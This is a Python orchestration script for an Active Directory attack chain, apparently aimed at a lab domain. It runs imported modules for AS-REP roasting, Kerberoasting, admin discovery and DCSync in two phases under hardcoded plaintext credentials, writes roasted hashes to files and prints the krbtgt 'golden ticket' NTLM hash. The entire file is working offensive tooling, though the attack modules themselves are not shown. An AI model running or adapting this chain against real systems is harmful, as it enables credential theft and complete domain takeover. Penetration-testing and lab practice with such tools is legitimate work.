import sys
from modules.smb_check import SMBConnectionCheck
from modules.ldap_bind import LDAPBindVerifier
from modules.asrep_scanner import ASREPScanner
from modules.asrep_attack import ASREPRoaster
from modules.kerberoast_scanner import KerberoastScanner
from modules.kerberoast_attack import KerberoastAttacker
from modules.admin_scanner import AdminScanner
from modules.dcsync_attack import DCSyncAttacker

def run_modules(modules, target_ip, domain, username, password, context_name):
    """
    Helper function to run a batch of modules under a specific user context.
    """
    print(f"\n" + "="*50)
    print(f"[*] STARTING PHASE: {context_name}")
    print(f"[*] User Context: {username}")
    print("="*50 + "\n")

    for module in modules:
        print(f"[*] Running Module: {module.get_name()}...")
        try:
            findings = module.run(target_ip, domain, username, password)

            if findings:
                print(f"    [V] Findings detected ({len(findings)}):")
                for finding in findings:
                    f_type = finding.get('type')
                    desc = finding.get('description')
                    status = finding.get('status', 'INFO')

                    # --- Formatting ---
                    if f_type == 'high_value_target':
                         print(f"        -> [$$$] {desc}")
                    elif f_type == 'golden_ticket_key':
                         print(f"        -> [👑] {desc}")
                         print(f"             HASH: {finding.get('ntlm_hash')}")
                    elif status == 'ERROR':
                         print(f"        -> [!] {desc}")
                    else:
                         print(f"        -> {desc}")
                    
                    # --- File Saving ---
                    if f_type == 'hash_extracted':
                        with open("hashes.txt", "w") as f:
                            f.write(finding.get('full_hash') + "\n")
                    if f_type == 'tgs_hash_extracted':
                        with open("hashes_tgs.txt", "w") as f:
                            f.write(finding.get('full_hash') + "\n")

            else:
                print("    [-] No findings.")

        except Exception as e:
            print(f"    [!] Error running module: {e}")
        print("-" * 30)

def main():
    # --- Configuration ---
    TARGET_IP = "192.168.50.10"
    DOMAIN = "cyberlab.local"

    # --- CREDENTIALS STORE ---
    # User 1: Low privilege (Initial Access)
    USER_LOW = "danny.support"
    PASS_LOW = "Password!123" 

    # User 2: High privilege (Admin) - Used for final attack
    USER_ADMIN = "ron.admin"
    PASS_ADMIN = "Password!123" # User confirmed same password

    # --- ATTACK CHAIN DEFINITION ---

    # PHASE 1: RECON & LATERAL MOVEMENT (Using Danny)
    # We scan, check vulnerabilities, and identify admins.
    modules_phase_1 = [
        SMBConnectionCheck(),
        LDAPBindVerifier(),
        ASREPScanner(),
        ASREPRoaster(),
        KerberoastScanner(),
        KerberoastAttacker(),
        AdminScanner()
    ]

    # PHASE 2: DOMAIN DOMINANCE (Using Ron)
    # We assume we cracked the admin password found in Phase 1
    # and now we use it to extract the Golden Ticket key.
    modules_phase_2 = [
        DCSyncAttacker()
    ]

    # --- EXECUTION ---
    # Run Phase 1 as Danny
    run_modules(modules_phase_1, TARGET_IP, DOMAIN, USER_LOW, PASS_LOW, "Standard Recon & Attack")

    # Run Phase 2 as Ron
    run_modules(modules_phase_2, TARGET_IP, DOMAIN, USER_ADMIN, PASS_ADMIN, "Privilege Escalation (End Game)")

if __name__ == "__main__":
    main()
